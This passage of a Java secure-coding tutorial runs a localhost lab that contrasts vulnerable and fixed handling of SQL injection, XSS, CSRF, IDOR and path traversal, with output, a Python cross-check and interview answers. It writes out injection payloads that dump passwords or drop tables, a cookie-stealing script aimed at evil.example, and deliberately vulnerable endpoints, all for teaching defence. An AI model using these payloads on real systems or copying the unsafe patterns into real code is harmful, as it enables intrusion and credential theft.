        try (Statement s = c.createStatement(); ResultSet r = s.executeQuery(sql)) { return rows(r); }
        catch (SQLException e) { return "error"; }
    }
    static String loginSafe(Connection c, String name, String pass) {        // DO: the SQL text is fixed, the values travel separately
        try (PreparedStatement p = c.prepareStatement("SELECT id, name, role FROM users WHERE name = ? AND pass = ?")) {
            p.setString(1, name); p.setString(2, pass);
            try (ResultSet r = p.executeQuery()) { return rows(r); }
        } catch (SQLException e) { return "error"; }
    }
    // ---- passwords: PBKDF2-HMAC-SHA256 from the JDK ----
    static byte[] pbkdf2(char[] pw, byte[] salt, int iters, int bits) throws Exception {
        return SecretKeyFactory.getInstance("PBKDF2WithHmacSHA256").generateSecret(new PBEKeySpec(pw, salt, iters, bits)).getEncoded();
    }
    static boolean sameBytes(byte[] a, byte[] b) { return MessageDigest.isEqual(a, b); }   // constant time for equal lengths
    // ---- path traversal ----
    static String safeResolve(String base, String user) {
        Path b = Paths.get(base).toAbsolutePath().normalize(), p = b.resolve(user).normalize();
        return p.startsWith(b) ? p.toString() : "REJECTED";                    // Path.startsWith compares whole name elements
    }
    static String hex(byte[] x) { StringBuilder b = new StringBuilder(); for (byte y : x) b.append(String.format("%02x", y)); return b.toString(); }
}
```

## 13. The lab: `OwaspLab.java` (JDK HttpServer on 127.0.0.1 + real SQLite)
```java
import com.sun.net.httpserver.*;
import java.net.*;
import java.net.http.*;
import java.nio.charset.StandardCharsets;
import java.security.SecureRandom;
import java.sql.*;
import java.util.*;
import java.util.concurrent.ConcurrentHashMap;

// Day 19 lab: SQL injection (real SQLite through JDBC), XSS, CSRF, IDOR and security headers on a real JDK HttpServer bound to 127.0.0.1
// (random free port), attacked with the JDK HttpClient. Prints nothing random (no port, no tokens, no timings), so 6 runs give the same md5.
public class OwaspLab {
    static void sec(String t) { System.out.println("\n=== " + t + " ==="); }
    static final SecureRandom RND = new SecureRandom();
    static String token() { byte[] b = new byte[32]; RND.nextBytes(b); return Base64.getUrlEncoder().withoutPadding().encodeToString(b); }
    static final Map<String, Integer> SESSIONS = new ConcurrentHashMap<>();      // session id -> user id
    static final Map<String, String> CSRF = new ConcurrentHashMap<>();           // session id -> CSRF token
    static final Map<Integer, Long> BALANCE = new ConcurrentHashMap<>(Map.of(2, 1000L, 3, 1000L));
    static Connection DB;

    static Map<String, String> query(String q) {
        Map<String, String> m = new LinkedHashMap<>(); if (q == null) return m;
        for (String kv : q.split("&")) { int i = kv.indexOf('='); m.put(URLDecoder.decode(i < 0 ? kv : kv.substring(0, i), StandardCharsets.UTF_8), i < 0 ? "" : URLDecoder.decode(kv.substring(i + 1), StandardCharsets.UTF_8)); }
        return m;
    }
    static String cookie(HttpExchange x, String name) {
        for (String h : x.getRequestHeaders().getOrDefault("Cookie", List.of()))
            for (String c : h.split(";\\s*")) if (c.startsWith(name + "=")) return c.substring(name.length() + 1);
        return null;
    }
    static void send(HttpExchange x, int code, String body, boolean secureHeaders) throws java.io.IOException {
        Headers h = x.getResponseHeaders(); h.set("Content-Type", "text/html; charset=utf-8");
        if (secureHeaders) {
            h.set("Content-Security-Policy", "default-src 'self'; script-src 'self'; object-src 'none'; frame-ancestors 'none'");
            h.set("X-Content-Type-Options", "nosniff"); h.set("Referrer-Policy", "no-referrer"); h.set("X-Frame-Options", "DENY");
        }
        byte[] b = body.getBytes(StandardCharsets.UTF_8); x.sendResponseHeaders(code, b.length); x.getResponseBody().write(b); x.close();
    }

    public static void main(String[] args) throws Exception {
        DB = Sec.db();
        sec("1. SQL injection: the glued query vs the prepared statement (real SQLite " + DB.getMetaData().getDatabaseProductVersion() + " via JDBC)");
        String[][] tries = {{"vicky", "chennai@26"}, {"vicky", "wrong"}, {"admin'--", "anything"}, {"' OR '1'='1' --", "x"}, {"x' OR 'a'='a", "x' OR 'a'='a"},
                {"x' UNION SELECT 1, name || ':' || pass, role FROM users --", ""}, {"O'Brien", "it's me"}};
        for (String[] t : tries) System.out.printf("  name=%-58s pass=%-14s unsafe %-75s safe %s%n", t[0], t[1], Sec.loginUnsafe(DB, t[0], t[1]), Sec.loginSafe(DB, t[0], t[1]));
        System.out.println("  stacked query \"vicky'; DROP TABLE users; --\": unsafe " + Sec.loginUnsafe(DB, "vicky'; DROP TABLE users; --", "") + " | users table still has "
                + Sec.rows(DB.createStatement().executeQuery("SELECT count(*) FROM users")) + " rows (sqlite-jdbc compiles only the FIRST statement and silently ignores the rest)");
        try (Statement s = DB.createStatement()) { s.executeUpdate("UPDATE users SET role = 'USER' WHERE id = 3; UPDATE users SET role = 'ADMIN' WHERE id = 3"); }
        System.out.println("  executeUpdate with two statements: ravi's role is now " + Sec.rows(DB.createStatement().executeQuery("SELECT role FROM users WHERE id = 3")) + " (executeUpdate ran BOTH statements, unlike executeQuery: a stacked UPDATE glued into an update statement WOULD run)");
        // things a ? cannot protect
        String sort = "name; --"; Set<String> allowed = Set.of("id", "name", "role");
        System.out.println("  ORDER BY ? is not possible (a ? is a VALUE, not a column name): sort=\"" + sort + "\" allowed? " + allowed.contains(sort) + " -> fall back to ORDER BY id");
        try (PreparedStatement p = DB.prepareStatement("SELECT name FROM users WHERE name LIKE ? ORDER BY id")) {
            p.setString(1, "%"); System.out.println("  LIKE ? with the user typing '%': " + Sec.rows(p.executeQuery()) + " (every user: % is a wildcard even inside a bound value)");
        }
        try (PreparedStatement p = DB.prepareStatement("SELECT name FROM users WHERE name LIKE ? ESCAPE '\\' ORDER BY id")) {
            p.setString(1, "%".replace("\\", "\\\\").replace("%", "\\%").replace("_", "\\_") + "%"); System.out.println("  escaped as \\% with ESCAPE '\\': " + Sec.rows(p.executeQuery()));
        }

        sec("2. Passwords: PBKDF2-HMAC-SHA256 from the JDK (javax.crypto)");
        byte[] salt = "fixed-demo-salt!".getBytes(StandardCharsets.UTF_8);    // a fixed salt ONLY so the printout repeats; use 16 random bytes per user
        byte[] h1 = Sec.pbkdf2("chennai@26".toCharArray(), salt, 600_000, 256), h2 = Sec.pbkdf2("chennai@26".toCharArray(), salt, 600_000, 256), h3 = Sec.pbkdf2("chennai@27".toCharArray(), salt, 600_000, 256);
        System.out.println("  hash(chennai@26) = " + Sec.hex(h1).substring(0, 32) + "... (600,000 iterations, 32 bytes)");
        System.out.println("  same password again equal? " + Sec.sameBytes(h1, h2) + " | one character different equal? " + Sec.sameBytes(h1, h3) + " | first bytes " + Sec.hex(h3).substring(0, 16));

        sec("3. Path traversal: resolve, normalize, then check the prefix BY PATH ELEMENTS");
        for (String u : List.of("reports/a.pdf", "../../../etc/passwd", "reports/../../files2/x", "/etc/passwd", "a/./b/../c.pdf", "..", "."))
            System.out.printf("  %-26s -> %s%n", u, Sec.safeResolve("/srv/dms/files", u));
        System.out.println("  the string-prefix trap: \"/srv/dms/files2/x\".startsWith(\"/srv/dms/files\") = " + "/srv/dms/files2/x".startsWith("/srv/dms/files")
                + " but Path.startsWith = " + java.nio.file.Path.of("/srv/dms/files2/x").startsWith(java.nio.file.Path.of("/srv/dms/files")));

        // ---- the web app ----
        HttpServer srv = HttpServer.create(new InetSocketAddress(InetAddress.getLoopbackAddress(), 0), 0);
        srv.createContext("/search-unsafe", x -> send(x, 200, "<p>Results for " + query(x.getRequestURI().getRawQuery()).getOrDefault("q", "") + "</p>", false));
        srv.createContext("/search", x -> send(x, 200, "<p>Results for " + Sec.escapeHtml(query(x.getRequestURI().getRawQuery()).getOrDefault("q", "")) + "</p>"
                + "<input value=\"" + Sec.escapeHtml(query(x.getRequestURI().getRawQuery()).getOrDefault("q", "")) + "\">"
                + "<script>var q = " + Sec.jsString(query(x.getRequestURI().getRawQuery()).getOrDefault("q", "")) + ";</script>", true));
        srv.createContext("/login", x -> {
            Map<String, String> f = query(new String(x.getRequestBody().readAllBytes(), StandardCharsets.UTF_8));
            String r = Sec.loginSafe(DB, f.getOrDefault("name", ""), f.getOrDefault("pass", ""));
            if (r.equals("[]")) { send(x, 401, "bad login", true); return; }
            String sid = token(); SESSIONS.put(sid, Integer.parseInt(r.substring(1).split("\\|")[0])); CSRF.put(sid, token());
            x.getResponseHeaders().add("Set-Cookie", "SID=" + sid + "; Path=/; HttpOnly; Secure; SameSite=Lax");
            send(x, 200, "welcome", true);
        });
        srv.createContext("/transfer-form", x -> {
            String sid = cookie(x, "SID"); if (sid == null || !SESSIONS.containsKey(sid)) { send(x, 401, "login first", true); return; }
            send(x, 200, "<form method=post action=/transfer><input type=hidden name=csrf value=\"" + CSRF.get(sid) + "\">...</form>", true);
        });
        srv.createContext("/transfer", x -> {
            if (!x.getRequestMethod().equals("POST")) { send(x, 405, "POST only", true); return; }   // state changes never on GET
            String sid = cookie(x, "SID"); Integer uid = sid == null ? null : SESSIONS.get(sid);
            if (uid == null) { send(x, 401, "login first", true); return; }
            Map<String, String> f = query(new String(x.getRequestBody().readAllBytes(), StandardCharsets.UTF_8));
            String sent = f.getOrDefault("csrf", ""), expected = CSRF.get(sid);
            if (!java.security.MessageDigest.isEqual(sent.getBytes(StandardCharsets.UTF_8), expected.getBytes(StandardCharsets.UTF_8))) { send(x, 403, "CSRF token missing or wrong", true); return; }
            long amt = Long.parseLong(f.get("amount")); BALANCE.merge(uid, -amt, Long::sum); BALANCE.merge(Integer.parseInt(f.get("to")), amt, Long::sum);
            send(x, 200, "sent " + amt, true);
        });
        srv.createContext("/docs-unsafe/", x -> {                    // IDOR: trusts the id in the URL
            int id = Integer.parseInt(x.getRequestURI().getPath().substring(13));
            try (PreparedStatement p = DB.prepareStatement("SELECT title FROM docs WHERE id = ?")) { p.setInt(1, id); send(x, 200, Sec.rows(p.executeQuery()), true); } catch (SQLException e) { send(x, 500, "db", true); }
        });
        srv.createContext("/docs/", x -> {                           // fixed: the owner comes from the SESSION, never from the request
            String sid = cookie(x, "SID"); Integer uid = sid == null ? null : SESSIONS.get(sid); if (uid == null) { send(x, 401, "login first", true); return; }
            int id = Integer.parseInt(x.getRequestURI().getPath().substring(6));
            try (PreparedStatement p = DB.prepareStatement("SELECT title FROM docs WHERE id = ? AND owner = ?")) {
                p.setInt(1, id); p.setInt(2, uid); String r = Sec.rows(p.executeQuery());
                send(x, r.equals("[]") ? 404 : 200, r.equals("[]") ? "not found" : r, true);       // 404, not 403: don't confirm the id exists
            } catch (SQLException e) { send(x, 500, "db", true); }
        });
        srv.start();
        String base = "http://127.0.0.1:" + srv.getAddress().getPort();
        HttpClient http = HttpClient.newHttpClient();
        java.util.function.BiFunction<String, String[], HttpResponse<String>> call = (path, kv) -> {
            try {
                HttpRequest.Builder b = HttpRequest.newBuilder(URI.create(base + path));
                String method = kv.length > 0 ? kv[0] : "GET", body = kv.length > 1 ? kv[1] : null, ck = kv.length > 2 ? kv[2] : null;
                if (ck != null) b.header("Cookie", ck);
                if (body != null) b.header("Content-Type", "application/x-www-form-urlencoded");
                b.method(method, body == null ? HttpRequest.BodyPublishers.noBody() : HttpRequest.BodyPublishers.ofString(body));
                return http.send(b.build(), HttpResponse.BodyHandlers.ofString());
            } catch (Exception e) { throw new RuntimeException(e); }
        };
        java.util.function.Function<String, String> enc = s -> URLEncoder.encode(s, StandardCharsets.UTF_8);

        sec("4. XSS: the same input echoed raw and escaped");
        String payload = "<script>fetch('//evil.example/?c='+document.cookie)</script>";
        System.out.println("  unsafe page: " + call.apply("/search-unsafe?q=" + enc.apply(payload), new String[0]).body());
        System.out.println("  safe page:   " + call.apply("/search?q=" + enc.apply(payload), new String[0]).body());
        String attr = "\" autofocus onfocus=\"alert(1)", js = "</script><script>alert(1)</script>";
        System.out.println("  attribute payload, safe page: " + call.apply("/search?q=" + enc.apply(attr), new String[0]).body().split("<input")[1].split(">")[0]);
        System.out.println("  </script> payload inside the script block, safe page: " + call.apply("/search?q=" + enc.apply(js), new String[0]).body().split("<script>")[1]);
        System.out.println("  HTML escaping is the WRONG tool inside a JS string: input \\ gives  var q = \"" + Sec.escapeHtml("\\") + "\";  (the backslash eats the closing quote: broken script) | jsString gives  var q = " + Sec.jsString("\\") + ";");
        HttpResponse<String> r = call.apply("/search?q=x", new String[0]);
        System.out.println("  security headers on the safe page:");
        for (String hd : List.of("content-security-policy", "x-content-type-options", "x-frame-options", "referrer-policy")) System.out.println("    " + hd + ": " + r.headers().firstValue(hd).orElse("-"));
        System.out.println("  unsafe page has a CSP? " + call.apply("/search-unsafe?q=x", new String[0]).headers().firstValue("content-security-policy").isPresent());

        sec("5. CSRF: a session cookie alone must not be enough");
        HttpResponse<String> lg = call.apply("/login", new String[]{"POST", "name=vicky&pass=" + enc.apply("chennai@26")});
        String setCookie = lg.headers().firstValue("set-cookie").orElse(""); String sid = setCookie.split(";")[0];
        System.out.println("  login -> " + lg.statusCode() + " | cookie attributes: " + setCookie.substring(setCookie.indexOf(';') + 2));
        HttpResponse<String> lg2 = call.apply("/login", new String[]{"POST", "name=ravi&pass=" + enc.apply("kochi#1")}); String sid2 = lg2.headers().firstValue("set-cookie").orElse("").split(";")[0];
        String form = call.apply("/transfer-form", new String[]{"GET", null, sid}).body(); String tok = form.split("value=\"")[1].split("\"")[0];
        String form2 = call.apply("/transfer-form", new String[]{"GET", null, sid2}).body(); String tok2 = form2.split("value=\"")[1].split("\"")[0];
        System.out.println("  token length " + tok.length() + " characters (32 random bytes, base64url) | different per session? " + !tok.equals(tok2));
        Object[][] csrfTries = {{"evil site's auto-submitted form: cookie, no token", "POST", "to=3&amount=500", sid},
                {"cookie + a token from ANOTHER session", "POST", "to=3&amount=500&csrf=" + tok2, sid},
                {"GET /transfer?to=3&amount=500 (an <img> tag)", "GET", null, sid},
                {"no cookie, right token", "POST", "to=3&amount=500&csrf=" + tok, null},
                {"the real form: cookie + its token", "POST", "to=3&amount=100&csrf=" + tok, sid}};
        for (Object[] t : csrfTries) { HttpResponse<String> z = call.apply("/transfer", new String[]{(String) t[1], (String) t[2], (String) t[3]}); System.out.printf("  %-52s -> %d %s%n", t[0], z.statusCode(), z.body()); }
        System.out.println("  balances: vicky " + BALANCE.get(2) + ", ravi " + BALANCE.get(3));

        sec("6. Broken access control (IDOR): vicky asks for ravi's document 102");
        System.out.println("  /docs-unsafe/102 -> " + call.apply("/docs-unsafe/102", new String[0]).body() + " (no login even needed)");
        HttpResponse<String> d1 = call.apply("/docs/102", new String[]{"GET", null, sid}), d2 = call.apply("/docs/101", new String[]{"GET", null, sid});
        System.out.println("  /docs/102 as vicky -> " + d1.statusCode() + " " + d1.body() + " | /docs/101 as vicky -> " + d2.statusCode() + " " + d2.body());
        srv.stop(0);
        System.out.println("\nserver stopped");
    }
}
```
Full real output (6 runs, md5 `575d5c05`; run with `javac -cp sqlite-jdbc-3.54.1.0.jar Sec.java OwaspLab.java` then `java -cp .:sqlite-jdbc-3.54.1.0.jar OwaspLab`):
```
=== 1. SQL injection: the glued query vs the prepared statement (real SQLite 3.54.1 via JDBC) ===
  name=vicky                                                      pass=chennai@26     unsafe [2|vicky|USER]                                                              safe [2|vicky|USER]
  name=vicky                                                      pass=wrong          unsafe []                                                                          safe []
  name=admin'--                                                   pass=anything       unsafe [1|admin|ADMIN]                                                             safe []
  name=' OR '1'='1' --                                            pass=x              unsafe [1|admin|ADMIN, 2|vicky|USER, 3|ravi|USER, 4|O'Brien|USER]                  safe []
  name=x' OR 'a'='a                                               pass=x' OR 'a'='a   unsafe [1|admin|ADMIN, 2|vicky|USER, 3|ravi|USER, 4|O'Brien|USER]                  safe []
  name=x' UNION SELECT 1, name || ':' || pass, role FROM users -- pass=               unsafe [1|O'Brien:it's me|USER, 1|admin:S3cret!|ADMIN, 1|ravi:kochi#1|USER, 1|vicky:chennai@26|USER] safe []
  name=O'Brien                                                    pass=it's me        unsafe error                                                                       safe [4|O'Brien|USER]
  stacked query "vicky'; DROP TABLE users; --": unsafe [2|vicky|USER] | users table still has [4] rows (sqlite-jdbc compiles only the FIRST statement and silently ignores the rest)
  executeUpdate with two statements: ravi's role is now [ADMIN] (executeUpdate ran BOTH statements, unlike executeQuery: a stacked UPDATE glued into an update statement WOULD run)
  ORDER BY ? is not possible (a ? is a VALUE, not a column name): sort="name; --" allowed? false -> fall back to ORDER BY id
  LIKE ? with the user typing '%': [admin, vicky, ravi, O'Brien] (every user: % is a wildcard even inside a bound value)
  escaped as \% with ESCAPE '\': []

=== 2. Passwords: PBKDF2-HMAC-SHA256 from the JDK (javax.crypto) ===
  hash(chennai@26) = c3b8cc56a2e3ee1a26cdbc3d4cdb434a... (600,000 iterations, 32 bytes)
  same password again equal? true | one character different equal? false | first bytes 4039664ec3dd3ccf

=== 3. Path traversal: resolve, normalize, then check the prefix BY PATH ELEMENTS ===
  reports/a.pdf              -> /srv/dms/files/reports/a.pdf
  ../../../etc/passwd        -> REJECTED
  reports/../../files2/x     -> REJECTED
  /etc/passwd                -> REJECTED
  a/./b/../c.pdf             -> /srv/dms/files/a/c.pdf
  ..                         -> REJECTED
  .                          -> /srv/dms/files
  the string-prefix trap: "/srv/dms/files2/x".startsWith("/srv/dms/files") = true but Path.startsWith = false

=== 4. XSS: the same input echoed raw and escaped ===
  unsafe page: <p>Results for <script>fetch('//evil.example/?c='+document.cookie)</script></p>
  safe page:   <p>Results for &lt;script&gt;fetch(&#x27;//evil.example/?c=&#x27;+document.cookie)&lt;/script&gt;</p><input value="&lt;script&gt;fetch(&#x27;//evil.example/?c=&#x27;+document.cookie)&lt;/script&gt;"><script>var q = "\u003cscript\u003efetch(\u0027//evil.example/?c=\u0027+document.cookie)\u003c/script\u003e";</script>
  attribute payload, safe page:  value="&quot; autofocus onfocus=&quot;alert(1)"
  </script> payload inside the script block, safe page: var q = "\u003c/script\u003e\u003cscript\u003ealert(1)\u003c/script\u003e";</script>
  HTML escaping is the WRONG tool inside a JS string: input \ gives  var q = "\";  (the backslash eats the closing quote: broken script) | jsString gives  var q = "\\";
  security headers on the safe page:
    content-security-policy: default-src 'self'; script-src 'self'; object-src 'none'; frame-ancestors 'none'
    x-content-type-options: nosniff
    x-frame-options: DENY
    referrer-policy: no-referrer
  unsafe page has a CSP? false

=== 5. CSRF: a session cookie alone must not be enough ===
  login -> 200 | cookie attributes: Path=/; HttpOnly; Secure; SameSite=Lax
  token length 43 characters (32 random bytes, base64url) | different per session? true
  evil site's auto-submitted form: cookie, no token    -> 403 CSRF token missing or wrong
  cookie + a token from ANOTHER session                -> 403 CSRF token missing or wrong
  GET /transfer?to=3&amount=500 (an <img> tag)         -> 405 POST only
  no cookie, right token                               -> 401 login first
  the real form: cookie + its token                    -> 200 sent 100
  balances: vicky 900, ravi 1100

=== 6. Broken access control (IDOR): vicky asks for ravi's document 102 ===
  /docs-unsafe/102 -> [Ravi payslip] (no login even needed)
  /docs/102 as vicky -> 404 not found | /docs/101 as vicky -> 200 [Vicky offer letter]

server stopped
```

## 14. The cross-check: `xcheck.py`
```python
# Independent check of Sec.java (JDK + sqlite-jdbc) against plain Python (standard library only: html, sqlite3, hashlib, posixpath).
#  part 1: 20,000 random strings -> escapeHtml vs Python's html.escape(s, quote=True)
#  part 2: 4,000 random logins (about half carry injection pieces) -> the UNSAFE glued query and the SAFE prepared query, each run by
#          Java (sqlite-jdbc) and by Python sqlite3 on its own copy of the same table: rows (or "error") must agree
#  part 3: 300 random (password, salt, iterations) -> PBKDF2-HMAC-SHA256 vs hashlib.pbkdf2_hmac
#  part 4: 4,000 random user paths -> safeResolve vs a posixpath model
# usage: python3 xcheck.py [damage] [seed]   ("damage" spoils every 100th Java answer: the check must count exactly those)
import sys, random, subprocess, os, html, sqlite3, hashlib, posixpath
seed = int(sys.argv[2]) if len(sys.argv) > 2 else 2919; R = random.Random(seed); damage = len(sys.argv) > 1 and sys.argv[1] == 'damage'
HERE = os.path.dirname(os.path.abspath(__file__)); JAR = '/tmp/d19/sqlite-jdbc-3.54.1.0.jar'
hx = lambda s: s.encode('utf-8').hex()
CH = list("abcXYZ019 &<>\"'/=;-%_") + ['é', 'சு', '🚢', '\t', '\\']
strs = [''.join(R.choice(CH) for _ in range(R.randint(0, 25))) for _ in range(20000)]
PIECES = ["'", "''", "--", " OR ", "1'='1", "'1'='1", " UNION SELECT id, pass, role FROM users", ";", "/*", "*/", "admin", "vicky", "chennai@26", "S3cret!",
          "O'Brien", "it's me", "x", " AND ", "=", " ", "%", "\"", "1", "role", "'ADMIN'", "name"]
CLASSIC = [("admin'--", 'anything'), ("admin' --", ''), ("' OR '1'='1' --", 'x'), ("' OR 1=1 --", ''), ("x' OR 'a'='a", "x' OR 'a'='a"),
           ("x' UNION SELECT 1, name || ':' || pass, role FROM users --", ''), ("admin'/*", '*/'), ("vicky'; DROP TABLE users; --", ''), ("' OR role='ADMIN' --", '')]
logins = []
for _ in range(4000):
    if R.random() < 0.15: logins.append(R.choice(CLASSIC)); continue
    if R.random() < 0.15: logins.append(R.choice([('admin', 'S3cret!'), ('vicky', 'chennai@26'), ("O'Brien", "it's me"), ('ravi', 'kochi#1')]))
    else: logins.append((''.join(R.choice(PIECES) for _ in range(R.randint(0, 5))), ''.join(R.choice(PIECES) for _ in range(R.randint(0, 5)))))
kd = [(''.join(R.choice(CH) for _ in range(R.randint(0, 12))), bytes(R.randrange(256) for _ in range(R.randint(1, 24))), R.randint(1, 3000)) for _ in range(300)]
SEG = ['..', '.', 'a', 'b', 'reports', '', 'etc', 'passwd', 'files2', 'dms', 'srv', '...', '..a', 'c.pdf']
paths = []
for _ in range(4000):
    p = '/'.join(R.choice(SEG) for _ in range(R.randint(1, 7)))
    if R.random() < 0.1: p = '/' + p
    paths.append(p)

lines = [f'E {hx(s)}' for s in strs] + [f'V {hx(n)} {hx(p)}' for n, p in logins] + [f'P {hx(n)} {hx(p)}' for n, p in logins] + [f'K {hx(p)} {s.hex()} {i}' for p, s, i in kd] + [f'T {hx(p)}' for p in paths]
D = '/tmp/d19/cls'; subprocess.run(['javac', '-cp', JAR, '-d', D, 'Sec.java', 'XRun.java'], cwd=HERE, check=True)
out = subprocess.run(['java', '-cp', f'{D}:{JAR}', 'XRun'], input='\n'.join(lines) + '\n', capture_output=True, text=True, check=True, encoding='utf-8').stdout.split('\n')[:-1]
assert len(out) == len(lines), (len(out), len(lines))
if damage: out = [x + '!' if i % 100 == 0 else x for i, x in enumerate(out)]
k = 0
def take(n):
    global k; r = out[k:k + n]; k += n; return r
j_e, j_v, j_p, j_k, j_t = take(len(strs)), take(len(logins)), take(len(logins)), take(len(kd)), take(len(paths))

# ---- Python side, written separately ----
py_e = [html.escape(s, quote=True).encode('utf-8').hex() for s in strs]
con = sqlite3.connect(':memory:')
con.executescript("CREATE TABLE users(id INTEGER PRIMARY KEY, name TEXT, pass TEXT, role TEXT);"
                  "INSERT INTO users VALUES (1,'admin','S3cret!','ADMIN'),(2,'vicky','chennai@26','USER'),(3,'ravi','kochi#1','USER'),(4,'O''Brien','it''s me','USER');")
def fmt(rows): return '[' + ', '.join('|'.join(str(v) for v in r) for r in rows) + ']'
def first_statement(sql):                      # what sqlite3_prepare compiles: the text up to the end of the first complete statement
    for i, ch in enumerate(sql):
        if ch == ';' and sqlite3.complete_statement(sql[:i + 1]): return sql[:i + 1]
    return sql
def unsafe(n, p):
    sql = "SELECT id, name, role FROM users WHERE name = '" + n + "' AND pass = '" + p + "'"
    try: return fmt(con.execute(sql).fetchall())
    except sqlite3.ProgrammingError as e:          # Python refuses two statements; sqlite-jdbc runs the first and silently drops the rest
        if 'one statement at a time' not in str(e): return 'error'
        try: return fmt(con.execute(first_statement(sql)).fetchall())
        except (sqlite3.Error, sqlite3.Warning): return 'error'
    except (sqlite3.Error, sqlite3.Warning): return 'error'
def safe(n, p): return fmt(con.execute("SELECT id, name, role FROM users WHERE name = ? AND pass = ?", (n, p)).fetchall())
py_v = [unsafe(n, p) for n, p in logins]; py_p = [safe(n, p) for n, p in logins]
py_k = [hashlib.pbkdf2_hmac('sha256', p.encode('utf-8'), s, i, 32).hex() for p, s, i in kd]
def resolve(u):
    base = '/srv/dms/files'; p = posixpath.normpath(posixpath.join(base, u))
    return p if p == base or p.startswith(base + '/') else 'REJECTED'
py_t = [resolve(p) for p in paths]

def cmp(name, a, b): print(f'{name}: {sum(x != y for x, y in zip(a, b))} differ (of {len(a)})')
print(f'seed {seed}')
cmp('escapeHtml vs html.escape', j_e, py_e)
cmp('UNSAFE glued login, Java vs Python sqlite3', j_v, py_v); cmp('SAFE prepared login, Java vs Python', j_p, py_p)
cmp('PBKDF2 Java vs hashlib', j_k, py_k); cmp('safeResolve vs posixpath model', j_t, py_t)
legit = {('admin', 'S3cret!'), ('vicky', 'chennai@26'), ("O'Brien", "it's me"), ('ravi', 'kochi#1')}
print('UNSAFE: logins that returned a user without the right password:', sum(v not in ('[]', 'error') and (n, p) not in legit for (n, p), v in zip(logins, py_v)),
      '| SQL errors:', sum(v == 'error' for v in py_v), '| returned the ADMIN row without its password:', sum('ADMIN' in v and (n, p) != ('admin', 'S3cret!') for (n, p), v in zip(logins, py_v)))
print('SAFE: logins that returned a user without the right password:', sum(v != '[]' and (n, p) not in legit for (n, p), v in zip(logins, py_p)), '| SQL errors:', sum(v == 'error' for v in py_p),
      '| legit logins that worked:', sum(v != '[]' for (n, p), v in zip(logins, py_p) if (n, p) in legit), 'of', sum((n, p) in legit for n, p in logins))
print('paths rejected:', sum(t == 'REJECTED' for t in py_t), 'of', len(paths))
if os.environ.get('SHOWDIFF'):
    for (n, p), a, b in zip(logins, j_v, py_v):
        if a != b: print(repr(n), repr(p), '| java', a, '| py', b)
```
Real result (seed 2919, then the damage test, then seed 77):
```
seed 2919
escapeHtml vs html.escape: 0 differ (of 20000)
UNSAFE glued login, Java vs Python sqlite3: 0 differ (of 4000)
SAFE prepared login, Java vs Python: 0 differ (of 4000)
PBKDF2 Java vs hashlib: 0 differ (of 300)
safeResolve vs posixpath model: 0 differ (of 4000)
UNSAFE: logins that returned a user without the right password: 541 | SQL errors: 1930 | returned the ADMIN row without its password: 483
SAFE: logins that returned a user without the right password: 0 | SQL errors: 0 | legit logins that worked: 541 of 541
paths rejected: 984 of 4000
--- damage (every 100th Java answer spoiled) ---
seed 2919
escapeHtml vs html.escape: 200 differ (of 20000)
UNSAFE glued login, Java vs Python sqlite3: 40 differ (of 4000)
SAFE prepared login, Java vs Python: 40 differ (of 4000)
PBKDF2 Java vs hashlib: 3 differ (of 300)
safeResolve vs posixpath model: 40 differ (of 4000)
UNSAFE: logins that returned a user without the right password: 541 | SQL errors: 1930 | returned the ADMIN row without its password: 483
SAFE: logins that returned a user without the right password: 0 | SQL errors: 0 | legit logins that worked: 541 of 541
paths rejected: 984 of 4000
--- seed 77 ---
seed 77
escapeHtml vs html.escape: 0 differ (of 20000)
UNSAFE glued login, Java vs Python sqlite3: 0 differ (of 4000)
SAFE prepared login, Java vs Python: 0 differ (of 4000)
PBKDF2 Java vs hashlib: 0 differ (of 300)
safeResolve vs posixpath model: 0 differ (of 4000)
UNSAFE: logins that returned a user without the right password: 547 | SQL errors: 1906 | returned the ADMIN row without its password: 476
SAFE: logins that returned a user without the right password: 0 | SQL errors: 0 | legit logins that worked: 490 of 490
paths rejected: 949 of 4000
```

## 15. Common mistakes
1. Gluing user input into SQL, JPQL, native queries or `ORDER BY` "just for this admin report".
2. Thinking `PreparedStatement` also protects column names and `LIKE` wildcards.
3. Escaping input on the way **in** (and double-escaping later) instead of encoding output for its context.
4. `th:utext` / `innerHTML` / `dangerouslySetInnerHTML` with user data.
5. HTML-escaping data placed inside JavaScript or URLs.
6. Disabling CSRF in a cookie-session app because "it's an API".
7. State changes on GET.
8. Trusting ids, roles or prices sent by the client (IDOR, mass assignment).
9. SHA-256/MD5 for passwords, no salt, `Random` for tokens, `equals` for secret comparison.
10. Accepting the JWT's own `alg`; long-lived JWTs with no revocation; secrets in the payload.
11. `String.startsWith` for path checks; using uploaded file names on disk.
12. Exposing Actuator, stack traces, or databases to the internet.
13. Logging passwords or tokens; not logging failed logins.
14. Failing open in an exception handler.
15. Outdated dependencies with known CVEs.

## 16. Every-corner checklist
- [ ] I can name the 2025 Top 10 in order with one example each, and say what changed from 2021.
- [ ] I can explain `admin'--`, `' OR '1'='1`, `UNION SELECT` and stacked queries, and why a prepared statement stops them.
- [ ] I know what parameters can't protect (identifiers, ORDER BY, LIKE wildcards) and the allowlist/escape fixes.
- [ ] I know JPQL/HQL/native query injection and second-order injection.
- [ ] Passwords: salted slow hash (PBKDF2 600k / bcrypt / Argon2id), DelegatingPasswordEncoder, constant-time compare, SecureRandom.
- [ ] XSS: reflected/stored/DOM; context encoding for body, attribute, JS string, URL; sanitizer for rich text; CSP and the other headers; HttpOnly.
- [ ] CSRF: token per session, SameSite Strict/Lax/None rules, no GET state changes, why bearer-token APIs don't need it, CORS ≠ CSRF.
- [ ] Access control: owner from the session, deny by default, 404 vs 403, mass assignment, SSRF.
- [ ] Path traversal: resolve + normalize + element-wise startsWith, symlinks, Zip Slip, generated file names.
- [ ] JWT: fixed algorithm, alg none, algorithm confusion, exp, short lifetimes, storage trade-offs.
- [ ] Misconfiguration (Actuator), supply chain (scanning, pinning, Log4Shell), deserialization, logging, failing closed.

## 17. Interview questions with answers
1. **What is SQL injection and how do you prevent it?** User input changes the structure of a SQL statement. Use parameterised queries (`PreparedStatement`, JPA named parameters), allowlists for identifiers, least-privilege DB users; validation is extra, not the fix.
2. **Does a PreparedStatement prevent all SQL injection?** It prevents injection through values. It can't parameterise table/column names or `ORDER BY` (use allowlists), and `LIKE` wildcards in values still need escaping. Concatenating inside a stored procedure or a native query reopens the hole.
3. **What is XSS? Types? Fix?** Attacker script runs in a victim's browser. Reflected, stored, DOM-based. Context-aware output encoding (templates that escape by default), sanitising allowed HTML, CSP, HttpOnly cookies.
